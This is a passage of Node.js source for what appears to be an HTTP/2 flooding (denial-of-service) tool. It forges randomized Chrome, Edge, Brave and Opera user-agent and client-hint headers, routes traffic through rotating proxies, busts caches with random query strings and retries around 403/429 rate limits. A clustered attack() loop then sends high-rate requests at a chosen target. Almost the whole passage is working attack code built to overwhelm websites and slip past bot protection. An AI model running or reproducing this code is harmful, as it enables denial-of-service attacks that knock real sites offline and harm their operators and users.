const rnd_130_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_129 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_129_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_128 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_128_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_127 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_127_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;
const rnd_126 = Math.floor(Math.random() * (7000 - 4000 + 1)) + 4000;
const rnd_126_last = Math.floor(Math.random() * (100 - 20 + 1)) + 20;

const chromeVersions = [
    "140.0."+rnd_140+"."+rnd_140_last,
    "139.0."+rnd_139+"."+rnd_139_last,
    "138.0."+rnd_138+"."+rnd_138_last,
    "137.0."+rnd_137+"."+rnd_137_last,
    "136.0."+rnd_136+"."+rnd_136_last,
    "135.0."+rnd_135+"."+rnd_135_last,
    "131.0."+rnd_131+"."+rnd_131_last,
    "130.0."+rnd_130+"."+rnd_130_last,
    "126.0."+rnd_126+"."+rnd_126_last,
    "127.0."+rnd_127+"."+rnd_127_last,
    "128.0."+rnd_128+"."+rnd_128_last,
    "129.0."+rnd_129+"."+rnd_129_last
];

const secChUaMap = {
    "126":`"Not/A)Brand";v="8", "Chromium";v="126", "Google Chrome";v="126"`,
"127":`"Not)A;Brand";v="99", "Google Chrome";v="127", "Chromium";v="127"`,
"128": `"Chromium";v="128", "Not;A=Brand";v="24", "Google Chrome";v="128"`,
"129":`"Google Chrome";v="129", "Not=A?Brand";v="8", "Chromium";v="129"`,
    "130": `"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"`,
    "131": `"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"`,
    "135": `"Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"`,
    "136": `"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"`,
    "137": `"Google Chrome";v="137", "Chromium";v="137", "Not/A)Brand";v="24"`,
    "138": `"Not)A;Brand";v="8", "Chromium";v="138", "Google Chrome";v="138"`,
    "139": `"Not;A=Brand";v="99", "Google Chrome";v="139", "Chromium";v="139"`,
    "140": `"Chromium";v="140", "Not=A?Brand";v="24", "Google Chrome";v="140"`
};

const fullVersionMap = {
        "126":`"Not)A;Brand";v="99.0.0.0", "Google Chrome";v="126.0.${rnd_126}.${rnd_126_last}", "Chromium";v="126.0.${rnd_126}.${rnd_126_last}"`,
"127":`"Not)A;Brand";v="99.0.0.0", "Google Chrome";v="127.0.${rnd_127}.${rnd_127_last}", "Chromium";v="127.0.${rnd_127}.${rnd_127_last}"`,
"128": `"Chromium";v="128.0.${rnd_128}.${rnd_128_last}", "Not;A=Brand";v="24.0.0.0", "Google Chrome";v="128.0.${rnd_128}.${rnd_128_last}"`,
"129":`"Google Chrome";v="129.0.${rnd_129}.${rnd_129_last}", "Not=A?Brand";v="8.0.0.0", "Chromium";v="129.0.${rnd_129}.${rnd_129_last}"`,
    "130": `"Chromium";v="130.0.${rnd_130}.${rnd_130_last}", "Google Chrome";v="130.0.${rnd_130}.${rnd_130_last}", "Not?A_Brand";v="99.0.0.0"`,
    "131": `"Google Chrome";v="131.0.${rnd_131}.${rnd_131_last}", "Chromium";v="131.0.${rnd_131}.${rnd_131_last}", "Not_A Brand";v="24.0.0.0"`,
    "135": `"Google Chrome";v="135.0.${rnd_135}.${rnd_135_last}", "Not-A.Brand";v="8.0.0.0", "Chromium";v="135.0.${rnd_135}.${rnd_135_last}"`,
    "136": `"Chromium";v="136.0.${rnd_136}.${rnd_136_last}", "Google Chrome";v="136.0.${rnd_136}.${rnd_136_last}", "Not.A/Brand";v="99.0.0.0"`,
    "137": `"Google Chrome";v="137.0.${rnd_137}.${rnd_137_last}", "Chromium";v="137.0.${rnd_137}.${rnd_137_last}", "Not/A)Brand";v="24.0.0.0"`,
    "138": `"Not)A;Brand";v="8.0.0.0", "Chromium";v="138.0.${rnd_138}.${rnd_138_last}", "Google Chrome";v="138.0.${rnd_138}.${rnd_138_last}"`,
    "139": `"Not;A=Brand";v="99.0.0.0", "Google Chrome";v="139.0.${rnd_139}.${rnd_139_last}", "Chromium";v="139.0.${rnd_139}.${rnd_139_last}"`,
    "140": `"Chromium";v="140.0.${rnd_140}.${rnd_140_last}", "Not=A?Brand";v="24.0.0.0", "Google Chrome";v="140.0.${rnd_140}.${rnd_140_last}"`
};

const osList = [

    { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" },
    { name: "X11; Linux x86_64", platform: "Linux", mobile: "?0" },
    { name: "Macintosh; Intel Mac OS X 10_15_7", platform: "macOS", mobile: "?0" },

    { name: "Linux; Android 14; Pixel 7", platform: "Android", mobile: "?1" },
    { name: "Linux; Android 13; Samsung Galaxy S23", platform: "Android", mobile: "?1" },
    { name: "iPhone; CPU iPhone OS 17_0 like Mac OS X", platform: "iOS", mobile: "?1" }

];

function randomChromeUA() {
    const version = chromeVersions[Math.floor(Math.random() * chromeVersions.length)];
    const major = version.split('.')[0];
    let os = osList[Math.floor(Math.random() * osList.length)];

    let userAgent;
    let secChUa = secChUaMap[major];
    let fullVersionList = fullVersionMap[major];
    let secChFetchSite = "none";

    if (os.platform === "Android") {
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Mobile Safari/537.36`;
} else if (os.platform === "iOS") {
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/${major}.0.0.0 Mobile/15E148 Safari/604.1`;

} else {

    const r = Math.random();
if (r < 0.96) {

    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Safari/537.36`;

} else if (r < 0.97) {

    os = { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" };
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Safari/537.36 Edg/${major}.0.0.0`;
    secChUa = secChUa.replace("Google Chrome", "Microsoft Edge");
    fullVersionList = fullVersionList.replace("Google Chrome", "Microsoft Edge");

} else if (r < 0.99) {

    os = { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" };
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${major}.0.0.0 Safari/537.36`;
    secChUa = secChUa.replace("Google Chrome", "Brave");
    fullVersionList = fullVersionList.replace("Google Chrome", "Brave");
     
} else {

    os = { name: "Windows NT 10.0; Win64; x64", platform: "Windows", mobile: "?0" };
    userAgent = `Mozilla/5.0 (${os.name}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36 OPR/122.0.0.0`;
    secChUa = `"Not)A;Brand";v="8", "Chromium";v="138", "Opera";v="122"`;
    fullVersionList = `"Not)A;Brand";v="8.0.0.0", "Chromium";v="138.0.7204.251", "Opera";v="122.0.5643.17"`;

}
}

    const secChUaPlatform = `"${os.platform}"`;
    const secChUaMobile = os.mobile;

    return {
        userAgent,
        secChUa,
        secChUaPlatform,
        secChUaMobile,
        fullVersionList
    };
}

async function attack() {
    statusStats = {}
    if (options.end && requestCount >= options.end) {
        console.log("Reached the specified number of requests. Stopping.");
        process.exit(0);
    }

    const currentTime = Date.now();
    ratelimit = ratelimit.filter(limit => currentTime - limit.timestamp <= 60000);

    let proxy;
    do {
        if (options.ip){
             proxy = options.ip.split(':');
        } else{
            proxy = proxies[Math.floor(Math.random() * proxies.length)].split(':');
        }
        
    } while (ratelimit.some(limit => limit.proxy === proxy[0] && (Date.now() - limit.timestamp) < 60000));

    const agent = new http.Agent({
        keepAlive: true,
        maxFreeSockets: Infinity,
        keepAliveMsecs: Infinity,
        maxSockets: Infinity,
        maxTotalSockets: Infinity
    });

   http.request({
    host: proxy[0],
    port: proxy[1],
    agent,
    method: 'CONNECT',
   
    path: `${parsed.hostname}:443`,
    headers: {
        'Host': `${parsed.hostname}:443`,
        'Proxy-Connection': 'Keep-Alive',
        'Connection': 'Keep-Alive',
    }
}).on("connect", async (res, socket) => {
        if (res.statusCode) {
            
            socket.setKeepAlive(true, 100000);
            const tlsSocket = createTLSSocket(parsed, socket);

            tlsSocket.on('secureConnect', async () => {
               // headers["ja3"] = generateJA3Fingerprint();
            });

            tlsSocket.on('error', () => {});

            const client = http2.connect(parsed.href, {
                createConnection: () => tlsSocket,
                initialWindowSize: 33554432,
                settings: {
                    headerTableSize: 65536,
                    maxConcurrentStreams: 100,
                    initialWindowSize: 33554432,
                    maxHeaderListSize: 262144,
                    enablePush: false,
                },
            }, async () => {
                function request(retryCount = 0) {
                    const ua = randomUserAgent();
            const randomParams = randomHexQuery();
            const additionalHeaders = randomHeaders();

            const chromeHeaders = randomChromeUA();

      let headers = { 
  ":method": "GET", 
  ":scheme": "https", 
  ":authority": parsed.host, 
  ":path": options.cache ? `${parsed.pathname}?${randomParams}` : parsed.pathname,
 
  "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7", 
  "Accept-Encoding":"gzip, deflate, br, zstd",
  "Accept-Language": randomlangHeader(),
   
  "Cache-Control": "max-age=0",
  "Priority": "u=0, i", 
  "Sec-Ch-Ua": `"Not;A=Brand";v="99.0.0.0", "Google Chrome";v="139.0.7258.68", "Chromium";v="139.0.7258.68"`,
  "Sec-Ch-Ua-Mobile": "?0", 
  "Sec-Ch-Ua-Platform": `"Windows"`,
  //"Sec-Ch-Ua-Full-Version-List": chromeHeaders.fullVersionList,
  "Sec-Fetch-Dest": "document", 
  "Sec-Fetch-Mode": "navigate", 
  "Sec-Fetch-Site": "none", 
  "Sec-Fetch-User": "?1", 
  "Upgrade-Insecure-Requests": "1", 
  "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36", 
  "Referer": randomrefererList(),

  // "Origin": `https://${parsed.host}`,
 "Cookie":options.cookie,
  ...additionalHeaders 
};
            
            const pathcer = [
                () => {
                    headers[":path"] = headers[":path"].replace(/^\//, '/index.php?');
                },
                () => {
                    headers[":path"] += `&_=${Date.now()}`;
                },
                () => {
                    headers["User-Agent"] = " Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36";
                },
                () => {
                    headers["Sec-Ch-Ua"] = `"Not;A=Brand";v="99.0.0.0", "Google Chrome";v="139.0.7258.68", "Chromium";v="139.0.7258.68"`;
                    headers["Sec-Ch-Ua-Mobile"] = "?0";
                    headers["Sec-Ch-Ua-Platform"] = `"Windows"`;
                }
            ];
            
                    const length = 6; 
                    headers[":path"] = options.query ? (parsed.pathname + `?0x${(n=Math.floor(Math.random()*Math.pow(16,length))).toString(16).padStart(length,'0')}=0x${n.toString(16).padStart(length,'0')}`) : parsed.pathname;


                    if (client.destroyed) return;

                    if (retryCount > 0 && retryCount <= pathcer.length) {
                        pathcer[retryCount - 1]();
                    }

                    const req = client.request(headers);
                    
                    req.on("response", (res) => {
                        const status = res[':status'];
                       

                        if (!statusStats[status]) statusStats[status] = 0;
                        statusStats[status]++;
                         const colors = [
                            [7,140,255],[35,121,255],[63,102,255],[91,84,255],
                            [119,65,255],[147,46,255],[175,28,255],[203,9,255],
                            [217,0,255],[255,0,200]
                        ];

                        const dateStr = new Date().toLocaleTimeString();
                        let coloredDate = '';
                        for (let i = 0; i < dateStr.length; i++) {
                            const color = colors[i % colors.length];
                            coloredDate += `\x1b[38;2;${color[0]};${color[1]};${color[2]}m${dateStr[i]}`;
                        }
                        coloredDate += '\033[0m';
                        let color = colorsascii.fg.reset;

                        const cfCache = res['cf-cache-status'] ? res['cf-cache-status'].toUpperCase() : null;
                        
                        if(status >= 200 && status < 300) {
                           color = colorsascii.fg.green;                       
                        } else if (status == 404){
                            color = colorsascii.fg.green;  
                        }
                        else if (status == 403){
                            color = colorsascii.fg.red;  
                        }
                        else if (status == 429){
                            color = colorsascii.fg.red;  
                        }
                        else if(status >= 400 && status < 500) {
                            color = colorsascii.fg.green;                             
                        } else if(status >= 500) {
                            color = colorsascii.fg.cyan;                             
                        } else {
                            color = colorsascii.fg.white;                               
                        }
                        if (!statusStats['PROXY']) statusStats['PROXY'] = proxy[0]+":"+proxy[1];

                        if ((status === 403 || status === 429) && options.ratelimit) {
                            ratelimit.push({ 
                                proxy: proxy, 
                                timestamp: Date.now(),
                                status: status
                            });

                            

                            if (retryCount < pathcer.length) {
                                setTimeout(() => request(retryCount + 1), Math.pow(2, retryCount) * 1000);
                            }

                            client.destroy();
                            return;
                        }

                        if (res['set-cookie']) {
                            cookieJar.setCookie(res['set-cookie'].join('; '), parsed.host);
                        }

                        if (options.redirect && (status >= 300 && status < 400) && res['location']) {
                            const newLocation = url.resolve(parsed.href, res['location']);
                            const newParsed = url.parse(newLocation);

                            headers[":path"] = newParsed.path;
                            headers[":authority"] = newParsed.host;

                            request();
                        } else {
                            req.close();
                        }

                        if (options.adaptive) {
                            if (status === 200) {
                                rate = Math.min(rate + 1, 100);
                            } else if (status >= 400 && status != 404) {
                                rate = Math.max(rate - 1, 1);
                            }
                        }
                    }).on('error', () => {
                        

                        if (retryCount < 3) {
                            setTimeout(() => request(retryCount + 1), Math.pow(2, retryCount) * 1000);
                        }
                    }).end();

                    requestCount++;

                    setTimeout(() => {
                        request();
                    }, 1000 / rate);
                }

                if (options.stealth) {
                    const delay = Math.random() * 1000;
                    setTimeout(() => request(), delay);
                } else {
                    request();
                }
            }).on('error', (err) => {
                if (err.code === "ERR_HTTP2_GOAWAY_SESSION" || err.code === "ECONNRESET") {
                    client.destroy();
                }
            });
        }
    }).on("error", () => {}).end();
}

const label = '\x1b[38;2;0;255;0mINFO\033[0m';
function timestamp() {
    return new Date()
        .toLocaleTimeString("tr-TR", { hour12: false }); // HH:MM:SS
}

if (cluster.isMaster) {
    const workers = new Map();
    process.stdin.resume();


    for (let i = 0; i < threads; i++) {
        const worker = cluster.fork();
        workers.set(worker.id, {
            instance: worker,
            stats: {},
            startTime: Date.now()
        });
    }

    cluster.on('message', (worker, message) => {
    const workerData = workers.get(worker.id);
    if (workerData) {
        workerData.stats = message.stats || {};

    }
});


    cluster.on('exit', (worker, code, signal) => {
        if (signal !== 'SIGTERM') {
            const newWorker = cluster.fork();
            workers.set(newWorker.id, {
                instance: newWorker,
                stats: {},
                startTime: Date.now()
            });
        }
    });

if (options.debug) {
    setInterval(() => {
        const totalStats = {};
        let proxyStr = null;


        const PROXY_CORE_WIDTH = "255.255.255.255:10000".length;
        const PROXY_FIELD_WIDTH = PROXY_CORE_WIDTH + 2; // '(' ve ')'

        for (const [workerId, workerData] of workers) {
            const stats = workerData.stats || {};

            if (!proxyStr && stats['PROXY']) {
                proxyStr = stats['PROXY'];
            }

            for (const status in stats) {
                if (status === 'PROXY') continue;
                totalStats[status] = (totalStats[status] || 0) + stats[status];
            }

            workerData.stats = {};
        }

        const formatted = Object.entries(totalStats)
            .map(([code, count]) => {
                let color;
                const nCode = Number(code);

                if (!Number.isNaN(nCode) && nCode >= 200 && nCode < 300) {
                    color = colorsascii.fg.green;
                } else if (nCode === 404) {
                    color = colorsascii.fg.green;
                } else if (nCode === 403 || nCode === 429) {
                    color = colorsascii.fg.red;
                } else if (!Number.isNaN(nCode) && nCode >= 400 && nCode < 500) {
                    color = colorsascii.fg.magenta;
                } else if (!Number.isNaN(nCode) && nCode >= 500) {
                    color = colorsascii.fg.cyan;
                } else {
                    color = colorsascii.fg.white;
                }

                return `${color}${code}${colorsascii.fg.white}: ${count}${colorsascii.reset}`;
            })
            .join(', ');

        const ts = timestamp();
        const statusOutput = (formatted && formatted.length > 0) ? `(${formatted})` : '(bisiyok)';

        if (proxyStr) {
            const proxyCore = String(proxyStr);
            const proxyWithParens = `(${proxyCore})`;
            const padLength = Math.max(0, PROXY_FIELD_WIDTH - proxyWithParens.length);
            const paddedAfter = ' '.repeat(padLength);
            const coloredProxy = `(Proxy: \x1b[3m\x1b[1m${colorsascii.fg.cyan}${proxyCore}${colorsascii.fg.white}\x1b[0m)`;

            console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | ${coloredProxy}${paddedAfter} | Status: ${statusOutput}`);
        } else if (statusOutput !== '(bisiyok)') {
            console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | Status: ${statusOutput}`);
        }

    }, 1000);
}

} else {
    loadProxies();
    
    const attackInterval = setInterval(() => {
        for (let i = 0; i < rate; i++) {
            attack();
        }
    }, 1000);

    if (options.debug) {

        setInterval(() => {
            if (process.connected) {
               process.send({
                stats: statusStats
            });
            }
        }, 250);
    }

    setTimeout(() => {
        clearInterval(attackInterval);
        process.exit(0);
    }, duration * 1000);
}
